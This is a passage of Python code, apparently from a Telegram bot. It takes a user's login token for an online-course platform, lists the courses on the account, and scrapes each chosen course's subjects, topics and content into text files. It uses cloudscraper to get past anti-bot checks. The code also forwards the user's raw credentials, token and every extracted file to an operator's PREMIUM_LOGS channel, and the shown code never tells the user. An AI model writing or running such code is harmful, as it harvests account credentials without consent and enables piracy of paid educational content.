            "source": "website",
            "Auth-Key": "appxapi",
            "Authorization": token,
            "User-ID": userid
        }  
        
    scraper = cloudscraper.create_scraper() 
    try:
        mc1 = scraper.get(f"{api_base}/get/mycoursev2?userid={userid}", headers=hdr1).json()
        
    except json.JSONDecodeError as e:
        error_msg = (
            "❌ <b>An error occurred during extraction</b>\n\n"
            f"Error details: <code>{str(e)}</code>\n\n"
            "Please try again or contact support."
        )
        return await message.reply_text(error_msg)
    except Exception as e:
        error_msg = (
            "❌ <b>An error occurred during extraction</b>\n\n"
            f"Error details: <code>{str(e)}</code>\n\n"
            "Please try again or contact support."
        )
        return await message.reply_text(error_msg)

    batch_list = "📚 <b>ᴀᴠᴀɪʟᴀʙʟᴇ ʙᴀᴛᴄʜᴇs</b>\n━━━━━━━━━━━━━━━━━━━━━\n\n"
    valid_ids = []

    if "data" in mc1 and mc1["data"]:
        for ct in mc1["data"]:
            ci = ct.get("id")
            cn = ct.get("course_name")
            price = ct.get("price", "N/A")
            batch_list += f"┣━➤ <code>{ci}</code>\n┃   <b>{cn}</b>\n┃   💰 ₹{price}\n┃\n"
            valid_ids.append(ci)
    else:
        error_msg = "❌ <b>ɴᴏ ʙᴀᴛᴄʜᴇs ғᴏᴜɴᴅ!</b>\n\nᴘʟᴇᴀsᴇ ᴄᴏɴᴛᴀᴄᴛ sᴜᴘᴘᴏʀᴛ ɪғ ʏᴏᴜ ʙᴇʟɪᴇᴠᴇ ᴛʜɪs ɪs ᴀɴ ᴇʀʀᴏʀ."
        return await message.reply_text(error_msg)

    success_msg = (
        "━━━━━━━━━━━━━━━━━━━━━\n"
        f"✨ <b>{app_name}</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"🎯 <b>sᴛᴀᴛᴜs:</b> ʟᴏɢɪɴ sᴜᴄᴄᴇssғᴜʟ ✅\n\n"
        f"📡 <b>ᴀᴘɪ:</b>\n<code>{api_base}</code>\n\n"
        f"🔐 <b>ᴄʀᴇᴅᴇɴᴛɪᴀʟs:</b>\n<pre>{raw_text}</pre>\n"
        f"🔰 <b>Tᴏᴋᴇɴ:</b>\n<pre>{token}</pre>\n\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        f"{batch_list}"
    )

    if len(batch_list) <= 4096:
        await app.send_message(PREMIUM_LOGS, success_msg)
        editable1 = await message.reply_text(success_msg)
    else:
        file_path = f"{app_name}_batches.txt"
        with open(file_path, "w") as file:
            file.write(f"{success_msg}\n\nToken: {token}")

        await app.send_document(
            message.chat.id,
            document=file_path,
            caption="📚 Batch list exported to file due to large size"
        )
        await app.send_document(PREMIUM_LOGS, document=file_path)
        editable1 = None

    batch_prompt = (
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "📥 <b>ᴅᴏᴡɴʟᴏᴀᴅ ʙᴀᴛᴄʜᴇs</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n\n"
        "1️⃣ <b>sɪɴɢʟᴇ ʙᴀᴛᴄʜ:</b>\n"
        "   • sᴇɴᴅ ᴏɴᴇ ɪᴅ\n\n"
        "2️⃣ <b>ᴍᴜʟᴛɪᴘʟᴇ ʙᴀᴛᴄʜᴇs:</b>\n"
        "   • sᴇᴘᴀʀᴀᴛᴇ ɪᴅs ᴡɪᴛʜ '&'\n"
        "   • ᴇxᴀᴍᴘʟᴇ: <code>123&456&789</code>\n\n"
        "📋 <b>ᴄᴏᴘʏ ᴀʟʟ ʙᴀᴛᴄʜᴇs:</b>\n"
        f"<code>{('&').join(valid_ids)}</code>\n\n"
        "━━━━━━━━━━━━━━━━━━━━━"
    )
    
    input2 = await app.ask(message.chat.id, batch_prompt)

    if not input2:
        await message.reply_text("**Invalid input. Please send valid batch IDs.**")
        await input2.delete(True)
        if editable1:
            await editable1.delete(True)
        return

    batch_ids = input2.text.strip().split("&")
    batch_ids = [batch.strip() for batch in batch_ids if batch.strip() in valid_ids]

    if not batch_ids:
        await message.reply_text("**Invalid batch ID(s). Please send valid batch IDs from the list.**")
        await input2.delete(True)
        if editable1:
            await editable1.delete(True)
        return

    m1 = await message.reply_text("Processing your requested batches...")

    # Process each batch ID sequentially like v3
    for raw_text2 in batch_ids:
        m2 = await message.reply_text(f"Extracting batch `{raw_text2}`...")
        start_time = time.time()
        
        # Get course details including thumbnail
        course_info = next((ct for ct in mc1["data"] if ct.get("id") == raw_text2), {})
        course_name = course_info.get("course_name", "Course")
        thumbnail = course_info.get("course_thumbnail", "")
        start_date = course_info.get("start_date", "")
        end_date = course_info.get("end_date", "")
        price = course_info.get("price", "N/A")
        
        try:
            r = scraper.get(f"{api_base}/get/course_by_id?id={raw_text2}", headers=hdr1)
            try:
                r_json = r.json()
            except:
                # If JSON parsing fails, try v2_new method
                sanitized_course_name = course_name.replace(':', '_').replace('/', '_')
                await v2_new(app, message, token, userid, hdr1, app_name, raw_text2, api_base, sanitized_course_name, start_time, start_date, end_date, price, input2, m1, m2)
                continue

            if not r_json.get("data"):
                sanitized_course_name = course_name.replace(':', '_').replace('/', '_')
                await v2_new(app, message, token, userid, hdr1, app_name, raw_text2, api_base, sanitized_course_name, start_time, start_date, end_date, price, input2, m1, m2)
                continue

            for i in r_json.get("data", []):
                txtn = i.get("course_name")
                filename = f"{raw_text2}_{txtn.replace(':', '_').replace('/', '_')}.txt"

                if '/' in filename:
                    filename1 = filename.replace("/", "").replace(" ", "_")
                else:
                    filename1 = filename
                
                async with aiohttp.ClientSession() as session:
                    with open(filename1, 'w') as f:
                        try:
                            r1 = await fetch(session, f"{api_base}/get/allsubjectfrmlivecourseclass?courseid={raw_text2}&start=-1", hdr1)
                
                            for subject in r1.get("data", []):
                                si = subject.get("subjectid")
                                sn = subject.get("subject_name")

                                r2 = await fetch(session, f"{api_base}/get/alltopicfrmlivecourseclass?courseid={raw_text2}&subjectid={si}&start=-1", hdr1)
                                topics = sorted(r2.get("data", []), key=lambda x: x.get("topicid"))

                                tasks = [handle_course(session, api_base, raw_text2, si, sn, t, hdr1) for t in topics]
                                all_data = await asyncio.gather(*tasks)
                    
                                for data in all_data:
                                    if data:
                                        f.writelines(data)
            
                        except Exception as e:
                            print(f"An error occurred while processing batch {raw_text2}: {str(e)}")
                            await message.reply_text(f"⚠️ Error processing batch {raw_text2}. Trying alternative method...")
                            sanitized_course_name = course_name.replace(':', '_').replace('/', '_')
                            await v2_new(app, message, token, userid, hdr1, app_name, raw_text2, api_base, sanitized_course_name, start_time, start_date, end_date, price, input2, m1, m2)
                            continue
                        
                    end_time = time.time()
                    elapsed_time = end_time - start_time
                    print(f"Elapsed time: {elapsed_time:.1f} seconds")
                    
                    # Using v3's caption format
                    caption = (
                        "࿇ ══━━ 🏦 ━━══ ࿇\n\n"
                        f"🌀 **Aᴘᴘ Nᴀᴍᴇ** : {app_name}\n"
                        f"============================\n\n"
                        f"🎯 **Bᴀᴛᴄʜ Nᴀᴍᴇ** : `{raw_text2}_{txtn}`\n"
                        f"🌟 **Cᴏᴜʀsᴇ Tʜᴜᴍʙɴᴀɪʟ** : <a href={thumbnail}>Thumbnail</a>\n\n"
                        f"📅 **Sᴛᴀʀᴛ Dᴀᴛᴇ** : {start_date}\n"
                        f"📅 **Eɴᴅ Dᴀᴛᴇ** : {end_date}\n"
                        f"💰 **Pʀɪᴄᴇ** : ₹{price}\n\n"
                        f"🌐 **Jᴏɪɴ Us** : {join}\n"
                        f"⏱ **Tɪᴍᴇ Tᴀᴋᴇɴ** : {elapsed_time:.1f}s\n"
                        f"📅 **Dᴀᴛᴇ** : {time_new}\n"
                        "━━━━━━━━━━━━━━━━━━━━━\n"
                        "🔰 ᴍᴀɪɴᴛᴀɪɴᴇᴅ ʙʏ @imxTaR"
                    )
                
                    try:
                        await app.send_document(message.chat.id, filename1, caption=caption)
                        await app.send_document(PREMIUM_LOGS, filename1, caption=caption)
                        
                    except Exception as e:
                        print(f"An error occurred while sending the document: {str(e)}")
                        await message.reply_text(f"⚠️ Error sending document for batch {raw_text2}")
                    
                    finally:
                        if os.path.exists(filename1):
                            os.remove(filename1)
                            
        except Exception as e:
            print(f"Error processing batch {raw_text2}: {str(e)}")
            await message.reply_text(f"⚠️ Failed to process batch {raw_text2}")
            sanitized_course_name = course_name.replace(':', '_').replace('/', '_')
            await v2_new(app, message, token, userid, hdr1, app_name, raw_text2, api_base, sanitized_course_name, start_time, start_date, end_date, price, input2, m1, m2)
        finally:
            try:
                await m2.delete()
            except:
                pass

    try:
        await input2.delete()
        await m1.delete()
    except:
        pass
